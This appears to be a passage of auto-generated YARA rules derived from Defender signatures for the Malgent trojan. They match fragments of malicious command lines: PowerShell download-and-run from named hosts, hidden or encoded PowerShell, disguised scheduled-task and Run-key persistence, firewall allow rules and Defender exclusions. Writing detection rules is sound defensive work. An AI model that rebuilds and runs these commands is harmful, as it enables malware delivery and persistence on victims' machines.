rule Trojan_Win32_Malgent_2147976556_16
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "50"
        strings_accuracy = "High"
    strings:
        $x_10_1 = "powershell" wide //weight: 10
        $x_10_2 = "-NoProfile" wide //weight: 10
        $x_10_3 = "-ExecutionPolicy Bypass" wide //weight: 10
        $x_10_4 = "ir*m" wide //weight: 10
        $x_10_5 = "//dd4c2c-12bc35233b71.reunionstream.cc/cinstall.ps1" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_17
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "70"
        strings_accuracy = "Low"
    strings:
        $x_10_1 = "netsh" wide //weight: 10
        $x_10_2 = "advfirewall" wide //weight: 10
        $x_10_3 = "rule" wide //weight: 10
        $x_10_4 = {6e 00 61 00 6d 00 65 00 3d 00 [0-1] 68 00 65 00 72 00 6f 00}  //weight: 10, accuracy: Low
        $x_10_5 = "dir=out" wide //weight: 10
        $x_10_6 = "action=allow" wide //weight: 10
        $x_10_7 = {70 00 72 00 6f 00 67 00 72 00 61 00 6d 00 3d 00 [0-1] 43 00 3a 00 5c 00 57 00 69 00 6e 00 64 00 6f 00 77 00 73 00 5c 00 53 00 79 00 73 00 74 00 65 00 6d 00 33 00 32 00 5c 00 68 00 65 00 72 00 6f 00 5c 00 68 00 65 00 72 00 6f 00 2e 00 65 00 78 00 65 00}  //weight: 10, accuracy: Low
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_18
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "40"
        strings_accuracy = "High"
    strings:
        $x_10_1 = "\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" wide //weight: 10
        $x_10_2 = "/t REG_SZ" wide //weight: 10
        $x_10_3 = "/v EvilDevlRMM-Agent" wide //weight: 10
        $x_10_4 = "\\AppData\\Local\\EvilDevlRMM\\rmm-agent.exe" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_19
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "70"
        strings_accuracy = "High"
    strings:
        $x_10_1 = "/c schtasks" wide //weight: 10
        $x_10_2 = "/Create" wide //weight: 10
        $x_10_3 = "/TN VicePortRuntime" wide //weight: 10
        $x_10_4 = "/SC DAILY" wide //weight: 10
        $x_10_5 = "/RU SYSTEM" wide //weight: 10
        $x_10_6 = "/RL HIGHEST" wide //weight: 10
        $x_10_7 = "\\AppData\\Local\\VicePort\\runtime\\vc_runtime.exe" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_20
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "40"
        strings_accuracy = "High"
    strings:
        $x_10_1 = "\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" wide //weight: 10
        $x_10_2 = "/t REG_SZ" wide //weight: 10
        $x_10_3 = "/v WaylabsTerminal" wide //weight: 10
        $x_10_4 = "\\AppData\\Roaming\\WaylabsTerminal\\waylabs-terminal.exe\\" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_21
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "70"
        strings_accuracy = "Low"
    strings:
        $x_10_1 = "powershell.exe" wide //weight: 10
        $x_10_2 = "-NoProfile" wide //weight: 10
        $x_10_3 = "-ExecutionPolicy Bypass" wide //weight: 10
        $x_10_4 = "-STA" wide //weight: 10
        $x_10_5 = "-WindowStyle Hidden" wide //weight: 10
        $x_10_6 = {2d 00 46 00 69 00 6c 00 65 00 20 00 [0-29] 5c 00 41 00 70 00 70 00 44 00 61 00 74 00 61 00 5c 00 4c 00 6f 00 63 00 61 00 6c 00 5c 00 4e 00 65 00 74 00 52 00 65 00 73 00 65 00 74 00 5c 00 4e 00 65 00 74 00 52 00 65 00 73 00 65 00 74 00 2e 00 70 00 73 00 31 00}  //weight: 10, accuracy: Low
        $x_10_7 = "-Mode GUI" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_22
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "100"
        strings_accuracy = "High"
    strings:
        $x_10_1 = "cmd.exe" wide //weight: 10
        $x_10_2 = "/D /c" wide //weight: 10
        $x_10_3 = "$x='??????" wide //weight: 10
        $x_10_4 = "????????????" wide //weight: 10
        $x_10_5 = "????.docx.lnk" wide //weight: 10
        $x_10_6 = "(@(gc" wide //weight: 10
        $x_10_7 = "-en utf8" wide //weight: 10
        $x_10_8 = "-raw $x," wide //weight: 10
        $x_10_9 = "($env:temp+'\\*\\'+$x))[0]" wide //weight: 10
        $x_10_10 = "-split ('5478'+'04044'))[1]" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_23
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "70"
        strings_accuracy = "Low"
    strings:
        $x_10_1 = "schtasks" wide //weight: 10
        $x_10_2 = "/Create" wide //weight: 10
        $x_10_3 = {2f 00 54 00 4e 00 20 00 [0-1] 53 00 79 00 73 00 53 00 6f 00 66 00 74 00 77 00 61 00 72 00 65 00 55 00 70 00 64 00 61 00 74 00 65 00 c2 00 b1 00 c2 00 a3 00 c2 00 bb 00 c3 00 ae 00}  //weight: 10, accuracy: Low
        $x_10_4 = {2f 00 54 00 52 00 20 00 [0-2] 43 00 3a 00 5c 00 57 00 69 00 6e 00 64 00 6f 00 77 00 73 00 5c 00 53 00 79 00 73 00 55 00 70 00 5c 00 53 00 79 00 73 00 53 00 6f 00 66 00 74 00 77 00 61 00 72 00 65 00 55 00 70 00 64 00 61 00 74 00 65 00 2e 00 65 00 78 00 65 00 [0-1] 20 00 2d 00 77 00 61 00 74 00 63 00 68 00 64 00 6f 00 67 00}  //weight: 10, accuracy: Low
        $x_10_5 = "/SC MINUTE" wide //weight: 10
        $x_10_6 = "/MO 1" wide //weight: 10
        $x_10_7 = "/RU SYSTEM" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_24
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "70"
        strings_accuracy = "Low"
    strings:
        $x_10_1 = "schtasks.exe" wide //weight: 10
        $x_10_2 = "/Create" wide //weight: 10
        $x_10_3 = {2f 00 54 00 4e 00 20 00 [0-1] 57 00 69 00 6e 00 64 00 6f 00 77 00 73 00 55 00 70 00 64 00 61 00 74 00 65 00}  //weight: 10, accuracy: Low
        $x_10_4 = {2f 00 54 00 52 00 20 00 [0-30] 5c 00 41 00 70 00 70 00 44 00 61 00 74 00 61 00 5c 00 4c 00 6f 00 63 00 61 00 6c 00 5c 00 4d 00 69 00 63 00 72 00 6f 00 73 00 6f 00 66 00 74 00 5c 00 57 00 69 00 6e 00 64 00 6f 00 77 00 73 00 52 00 75 00 6e 00 74 00 69 00 6d 00 65 00 5c 00 52 00 75 00 6e 00 74 00 69 00 6d 00 65 00 42 00 72 00 6f 00 6b 00 65 00 72 00 48 00 6f 00 73 00 74 00 2e 00 65 00 78 00 65 00}  //weight: 10, accuracy: Low
        $x_10_5 = "/SC ONLOGON" wide //weight: 10
        $x_10_6 = "/DELAY" wide //weight: 10
        $x_10_7 = "/RL HIGHEST" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_25
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "60"
        strings_accuracy = "Low"
    strings:
        $x_10_1 = "schtasks" wide //weight: 10
        $x_10_2 = "/create" wide //weight: 10
        $x_10_3 = "/tn MicrosoftEdgeUpdateTaskMachineUA" wide //weight: 10
        $x_10_4 = {2f 00 74 00 72 00 20 00 [0-28] 5c 00 41 00 70 00 70 00 44 00 61 00 74 00 61 00 5c 00 4c 00 6f 00 63 00 61 00 6c 00 5c 00 4d 00 69 00 63 00 72 00 6f 00 73 00 6f 00 66 00 74 00 5c 00 45 00 64 00 67 00 65 00 55 00 70 00 64 00 61 00 74 00 65 00 5c 00 4d 00 69 00 63 00 72 00 6f 00 73 00 6f 00 66 00 74 00 45 00 64 00 67 00 65 00 55 00 70 00 64 00 61 00 74 00 65 00 48 00 65 00 6c 00 70 00 65 00 72 00 2e 00 65 00 78 00 65 00}  //weight: 10, accuracy: Low
        $x_10_5 = "/sc minute" wide //weight: 10
        $x_10_6 = "/mo 5" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_26
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "60"
        strings_accuracy = "Low"
    strings:
        $x_10_1 = "schtasks.exe" wide //weight: 10
        $x_10_2 = "/create" wide //weight: 10
        $x_10_3 = "/tn WindowsUpdateOrchestrator" wide //weight: 10
        $x_10_4 = {2f 00 74 00 72 00 20 00 [0-1] 43 00 3a 00 5c 00 50 00 72 00 6f 00 67 00 72 00 61 00 6d 00 44 00 61 00 74 00 61 00 5c 00 4d 00 69 00 63 00 72 00 6f 00 73 00 6f 00 66 00 74 00 5c 00 57 00 69 00 6e 00 64 00 6f 00 77 00 73 00 5c 00 43 00 61 00 63 00 68 00 65 00 73 00 5c 00 73 00 76 00 63 00 68 00 6f 00 73 00 74 00 2e 00 65 00 78 00 65 00 20 00 2d 00 2d 00 73 00 65 00 72 00 76 00 69 00 63 00 65 00}  //weight: 10, accuracy: Low
        $x_10_5 = "/sc onlogon" wide //weight: 10
        $x_10_6 = "/rl highest" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_27
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "90"
        strings_accuracy = "High"
    strings:
        $x_10_1 = "cmd.exe" wide //weight: 10
        $x_10_2 = "/C powershell" wide //weight: 10
        $x_10_3 = "-NoProfile" wide //weight: 10
        $x_10_4 = "Compress-Archive" wide //weight: 10
        $x_10_5 = "-Path" wide //weight: 10
        $x_10_6 = "\\AppData\\Local\\Temp\\source_output\\*" wide //weight: 10
        $x_10_7 = "-DestinationPath" wide //weight: 10
        $x_10_8 = "\\AppData\\Local\\Temp\\Final_Hunter_1041.zip" wide //weight: 10
        $x_10_9 = "-Force" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_28
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "100"
        strings_accuracy = "High"
    strings:
        $x_10_1 = "-NoProfile" wide //weight: 10
        $x_10_2 = "-ExecutionPolicy Bypass" wide //weight: 10
        $x_10_3 = "Set-ScheduledTask" wide //weight: 10
        $x_10_4 = "-TaskName" wide //weight: 10
        $x_10_5 = {53 00 79 00 73 00 53 00 6f 00 66 00 74 00 77 00 61 00 72 00 65 00 55 00 70 00 64 00 61 00 74 00 65 00 c2 00 b1 00 c2 00 a3 00 c2 00 bb 00 c3 00 ae 00}  //weight: 10, accuracy: High
        $x_10_6 = "-Settings" wide //weight: 10
        $x_10_7 = "New-ScheduledTaskSettingsSet" wide //weight: 10
        $x_10_8 = "-AllowStartIfOnBatteries" wide //weight: 10
        $x_10_9 = "-DontStopIfGoingOnBatteries" wide //weight: 10
        $x_10_10 = "-StartWhenAvailable" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_29
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "70"
        strings_accuracy = "High"
    strings:
        $x_10_1 = "powershell.exe" wide //weight: 10
        $x_10_2 = "-NoProfile" wide //weight: 10
        $x_10_3 = "-ExecutionPolicy Bypass" wide //weight: 10
        $x_10_4 = "-Enc UgBlAGcAaQBzAHQAZQByAC0AUwBjAGgAZQBkAHUAbABlAGQAVABhAHMA" wide //weight: 10
        $x_10_5 = "XABBAHAAcABEAGEAdABhAFwAUgBvAGEAbQBpAG4AZwBc" wide //weight: 10
        $x_10_6 = "AEUAeABlAGMAdQB0AGUA" wide //weight: 10
        $x_10_7 = "QQBsAGwAbwB3AFMAdABhAHIAdABJAGYATwBuAEIAYQB0AHQAZQByAGkAZQBz" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_30
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "100"
        strings_accuracy = "Low"
    strings:
        $x_10_1 = "powershell.exe" wide //weight: 10
        $x_10_2 = "-ExecutionPolicy Bypass" wide //weight: 10
        $x_10_3 = "JABFAHIAcgBvAHIAQQBjAHQAaQBvAG4AUAByAGUAZgBlAHIAZQBuAGMAZQA9A" wide //weight: 10
        $x_10_4 = {63 00 41 00 51 00 77 00 41 00 36 00 41 00 46 00 77 00 41 00 56 00 51 00 42 00 7a 00 41 00 47 00 55 00 41 00 63 00 67 00 42 00 7a 00 41 00 46 00 77 00 41 00 [0-16] 63 00 41 00 45 00 45 00 41 00 63 00 41 00 42 00 77 00 41 00 45 00 51 00 41 00 59 00 51 00 42 00 30 00 41 00 47 00 45 00 41 00 58 00 41 00 42 00 4d 00 41 00 47 00 38 00 41 00 59 00 77 00 42 00 68 00 41 00 47 00 77 00 41 00 58 00 41 00 42 00 55 00 41 00 47 00 55 00 41 00 62 00 51 00 42 00 77 00 41 00 43 00 63 00 41 00}  //weight: 10, accuracy: Low
        $x_10_5 = "cAQwA6AFwAUAByAG8AZwByAGEAbQBEAGEAdABhACcA" wide //weight: 10
        $x_10_6 = "BAGQAZAAtAE0AcABQAHIAZQBmAGUAcgBlAG4AYwBlA" wide //weight: 10
        $x_10_7 = {4a 00 77 00 42 00 44 00 41 00 44 00 6f 00 41 00 58 00 41 00 42 00 56 00 41 00 48 00 4d 00 41 00 5a 00 51 00 42 00 79 00 41 00 48 00 4d 00 41 00 58 00 41 00 [0-17] 77 00 41 00 51 00 51 00 42 00 77 00 41 00 48 00 41 00 41 00 52 00 41 00 42 00 68 00 41 00 48 00 51 00 41 00 59 00 51 00 42 00 63 00 41 00 45 00 77 00 41 00 62 00 77 00 42 00 6a 00 41 00 47 00 45 00 41 00 62 00 41 00 42 00 63 00 41 00 46 00 51 00 41 00 5a 00 51 00 42 00 74 00 41 00 48 00 41 00 41 00 58 00 41 00 42 00 79 00 41 00 48 00 55 00 41 00 62 00 67 00 42 00 66 00 41 00 44 00 41 00 41 00 4d 00 41 00 41 00 77 00 41 00 44 00 49 00 41 00}  //weight: 10, accuracy: Low
        $x_10_8 = {63 00 41 00 51 00 77 00 41 00 36 00 41 00 46 00 77 00 41 00 53 00 51 00 42 00 75 00 41 00 48 00 41 00 41 00 64 00 51 00 42 00 30 00 41 00 46 00 77 00 41 00 [0-27] 34 00 41 00 5a 00 51 00 42 00 34 00 41 00 47 00 55 00 41 00 4a 00 77 00}  //weight: 10, accuracy: Low
        $x_10_9 = "EAZABkAC0ATQBwAFAAcgBlAGYAZQByAGUAbgBjAGUA" wide //weight: 10
        $x_10_10 = "tAEUAeABjAGwAdQBzAGkAbwBuAFAAcgBvAGMAZQBzAHMAIAAkAHAA" wide //weight: 10
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_31
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "44"
        strings_accuracy = "Low"
    strings:
        $x_10_1 = "powershell.exe" wide //weight: 10
        $x_10_2 = "-NoProfile" wide //weight: 10
        $x_10_3 = "-WindowStyle Hidden" wide //weight: 10
        $x_2_4 = "nAGgAdAB0AHAAcwA6AC8ALwB0AC0AdAByAHUAcwB0AHIAZQBzAHQALgBjAG8AbQAvAHAAPwB0AD0A" wide //weight: 2
        $x_2_5 = "nAGgAdAB0AHAAOgAvAC8ANQAyADMAOQA5ADcAMAA3ADQALwBwAD8AdAA9ADAANgA0ADQAOAA5ADkAOQA5ADMAOAAzACcA" wide //weight: 2
        $x_3_6 = {63 00 41 00 61 00 41 00 42 00 30 00 41 00 48 00 51 00 41 00 63 00 41 00 42 00 7a 00 41 00 44 00 6f 00 41 00 4c 00 77 00 41 00 76 00 41 00 47 00 63 00 41 00 61 00 51 00 42 00 30 00 41 00 47 00 67 00 41 00 64 00 51 00 42 00 69 00 41 00 43 00 34 00 41 00 63 00 41 00 42 00 33 00 41 00 43 00 38 00 41 00 63 00 41 00 41 00 2f 00 41 00 48 00 51 00 41 00 50 00 51 00 ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? 51 00 41 00 6e 00 41 00}  //weight: 3, accuracy: Low
        $x_3_7 = "nAGgAdAB0AHAAOgAvAC8AagA3AHQAcgBhAGMAawBlAHIALgBnAGIALgBuAGUAdAAvAHAAPwB0AD0AMAA2ADQANAA4ADkAOQA5ADkAMwA4ADMAJw" wide //weight: 3
        $x_4_8 = "sATgBlAHQALgBIAHQAdABwAFcAZQBiAFIAZQBxAHUAZQBzAHQAXQA6ADoAQwByAGUAYQB0AGUAKA" wide //weight: 4
        $x_4_9 = "WwBOAGUAdAAuAEgAdAB0AHAAVwBlAGIAUgBlAHEAdQBlAHMAdABdADoAOgBDAHIAZQBhAHQAZQAoA" wide //weight: 4
        $x_5_10 = "nAGgAdAB0AHAAcwA6AC8ALwB0AC0AdAByAHUAcwB0AHIAZQBzAHQALgBjAG8AbQAvAHAAcgBvAGwAaQB2ADIAOQAyADkALwBhAHAAaQA/AHQAPQA5AGIAMQA" wide //weight: 5
        $x_5_11 = "cAaAB0AHQAcAA6AC8ALwA1ADIAMwA5ADkANwAwADcANAAvAGsAaQA5AGEAbwA0AHcAcABkAG4ALwBhAHAAaQA/AHQAPQBkAGEANQA4AGQAYgBmADMAZgBmAD" wide //weight: 5
    condition:
        (filesize < 20MB) and
        (
            ((2 of ($x_10_*) and 2 of ($x_5_*) and 1 of ($x_4_*) and 2 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_5_*) and 2 of ($x_4_*) and 1 of ($x_3_*) and 2 of ($x_2_*))) or
            ((2 of ($x_10_*) and 2 of ($x_5_*) and 2 of ($x_4_*) and 2 of ($x_3_*))) or
            ((3 of ($x_10_*) and 1 of ($x_4_*) and 2 of ($x_3_*) and 2 of ($x_2_*))) or
            ((3 of ($x_10_*) and 2 of ($x_4_*) and 1 of ($x_3_*) and 2 of ($x_2_*))) or
            ((3 of ($x_10_*) and 2 of ($x_4_*) and 2 of ($x_3_*))) or
            ((3 of ($x_10_*) and 1 of ($x_5_*) and 2 of ($x_3_*) and 2 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_5_*) and 1 of ($x_4_*) and 1 of ($x_3_*) and 1 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_5_*) and 1 of ($x_4_*) and 2 of ($x_3_*))) or
            ((3 of ($x_10_*) and 1 of ($x_5_*) and 2 of ($x_4_*) and 1 of ($x_2_*))) or
            ((3 of ($x_10_*) and 1 of ($x_5_*) and 2 of ($x_4_*) and 1 of ($x_3_*))) or
            ((3 of ($x_10_*) and 2 of ($x_5_*) and 2 of ($x_2_*))) or
            ((3 of ($x_10_*) and 2 of ($x_5_*) and 1 of ($x_3_*) and 1 of ($x_2_*))) or
            ((3 of ($x_10_*) and 2 of ($x_5_*) and 2 of ($x_3_*))) or
            ((3 of ($x_10_*) and 2 of ($x_5_*) and 1 of ($x_4_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win32_Malgent_2147976556_32
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_CMDHSTR_EXT"
        threshold = "50"
        strings_accuracy = "Low"
    strings:
        $x_10_1 = "powershell.exe" wide //weight: 10
        $x_10_2 = "-NoProfile" wide //weight: 10
        $x_10_3 = "-WindowStyle Hidden" wide //weight: 10
        $x_2_4 = "WwBTAHkAcwB0AGUAbQAuAE4AZQB0AC4AVwBlAGIAUgBlAHEAdQBlAHMAdABdADoAOg" wide //weight: 2
        $x_2_5 = "nAGgAdAB0AHAAcwA6AC8ALwB0AC0AdAByAHUAcwB0AHIAZQBzAHQALgBjAG8AbQAvAHAAPwB0AD0A" wide //weight: 2
        $x_2_6 = "nAGgAdAB0AHAAOgAvAC8ANQAyADMAOQA5ADcAMAA3ADQALwBwAD8AdAA9ADAANgA0ADQAOAA5ADkAOQA5ADMAOAAzACcA" wide //weight: 2
        $x_3_7 = "SABLAEMAVQA6AFwAUwBvAGYAdAB3AGEAcgBlAFwAVgBhAGwAdgBlAFwAUwB0AGUAYQBtAFwAQQBjAHQAaQB2AGUAUAByAG8AYwBlAHMAcw" wide //weight: 3
        $x_3_8 = {63 00 41 00 61 00 41 00 42 00 30 00 41 00 48 00 51 00 41 00 63 00 41 00 42 00 7a 00 41 00 44 00 6f 00 41 00 4c 00 77 00 41 00 76 00 41 00 47 00 63 00 41 00 61 00 51 00 42 00 30 00 41 00 47 00 67 00 41 00 64 00 51 00 42 00 69 00 41 00 43 00 34 00 41 00 63 00 41 00 42 00 33 00 41 00 43 00 38 00 41 00 63 00 41 00 41 00 2f 00 41 00 48 00 51 00 41 00 50 00 51 00 ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? 51 00 41 00 6e 00 41 00}  //weight: 3, accuracy: Low
        $x_3_9 = "EAGUAZgBhAHUAbAB0AFcAZQBiAFAAcgBvAHgAeQ" wide //weight: 3
        $x_3_10 = "nAGgAdAB0AHAAOgAvAC8AagA3AHQAcgBhAGMAawBlAHIALgBnAGIALgBuAGUAdAAvAHAAPwB0AD0AMAA2ADQANAA4ADkAOQA5ADkAMwA4ADMAJw" wide //weight: 3
        $x_4_11 = "nACAALQBFAEEAIABTAGkAbABlAG4AdABsAHkAQwBvAG4AdABpAG4AdQBlACkALgBBAGMAdABpAHYAZQBVAHMAZQByADsAaQBmACgAJABhACkAewAkAGkAZAA" wide //weight: 4
        $x_4_12 = "WwBOAGUAdAAuAFMAZQByAHYAaQBjAGUAUABvAGkAbgB0AE0AYQBuAGEAZwBlAHIAXQA6ADoA" wide //weight: 4
        $x_4_13 = "OAGUAdwAtAE8AYgBqAGUAYwB0A" wide //weight: 4
        $x_4_14 = "bAE4AZQB0AC4AUwBlAHIAdgBpAGMAZQBQAG8AaQBuAHQATQBhAG4AYQBnAGUAcgBdADoAOg" wide //weight: 4
        $x_5_15 = "JwAgAC0ARQBBACAAUwBpAGwAZQBuAHQAbAB5AEMAbwBuAHQAaQBuAHUAZQApAC4AUwB0AGUAYQBtAFAAYQB0AGgAOwBpAGYAKAAkAHMAcAApAHsAJAB2AD0A" wide //weight: 5
        $x_5_16 = "bAE4AZQB0AC4ASAB0AHQAcABXAGUAYgBSAGUAcQB1AGUAcwB0AF0AOgA6AEMAcgBlAGEAdABlACgA" wide //weight: 5
        $x_5_17 = "UwB5AHMAdABlAG0ALgBOAGUAdAAuAFcAZQBiAFAAcgBvAHgAeQ" wide //weight: 5
        $x_5_18 = "sATgBlAHQALgBIAHQAdABwAFcAZQBiAFIAZQBxAHUAZQBzAHQAXQA6ADoAQwByAGUAYQB0AGUAKA" wide //weight: 5
        $x_6_19 = "JwA7AGkAZgAoAFQAZQBzAHQALQBQAGEAdABoACAAJAB2ACkAewAkAHQAPQBHAGUAdAAtAEMAbwBuAHQAZQBuAHQAIAAkAHYAIAAtAFIAYQB3ADsAJABtAD0A" wide //weight: 6
        $x_6_20 = "WwBOAGUAdAAuAEgAdAB0AHAAVwBlAGIAUgBlAHEAdQBlAHMAdABdADoAOgBDAHIAZQBhAHQAZQAoA" wide //weight: 6
        $x_6_21 = "oAHQAdABwAHMAOgAvAC8AcwB0AHIAZQBhAG0ALgBsAG8AYwBhAGwALwBvAG4AYwBvAG4AbgBlAGMAdAAuAHAAcwAxA" wide //weight: 6
    condition:
        (filesize < 20MB) and
        (
            ((4 of ($x_5_*) and 3 of ($x_4_*) and 4 of ($x_3_*) and 3 of ($x_2_*))) or
            ((4 of ($x_5_*) and 4 of ($x_4_*) and 3 of ($x_3_*) and 3 of ($x_2_*))) or
            ((4 of ($x_5_*) and 4 of ($x_4_*) and 4 of ($x_3_*) and 1 of ($x_2_*))) or
            ((1 of ($x_6_*) and 2 of ($x_5_*) and 4 of ($x_4_*) and 4 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_6_*) and 3 of ($x_5_*) and 3 of ($x_4_*) and 4 of ($x_3_*) and 3 of ($x_2_*))) or
            ((1 of ($x_6_*) and 3 of ($x_5_*) and 4 of ($x_4_*) and 3 of ($x_3_*) and 2 of ($x_2_*))) or
            ((1 of ($x_6_*) and 3 of ($x_5_*) and 4 of ($x_4_*) and 4 of ($x_3_*) and 1 of ($x_2_*))) or
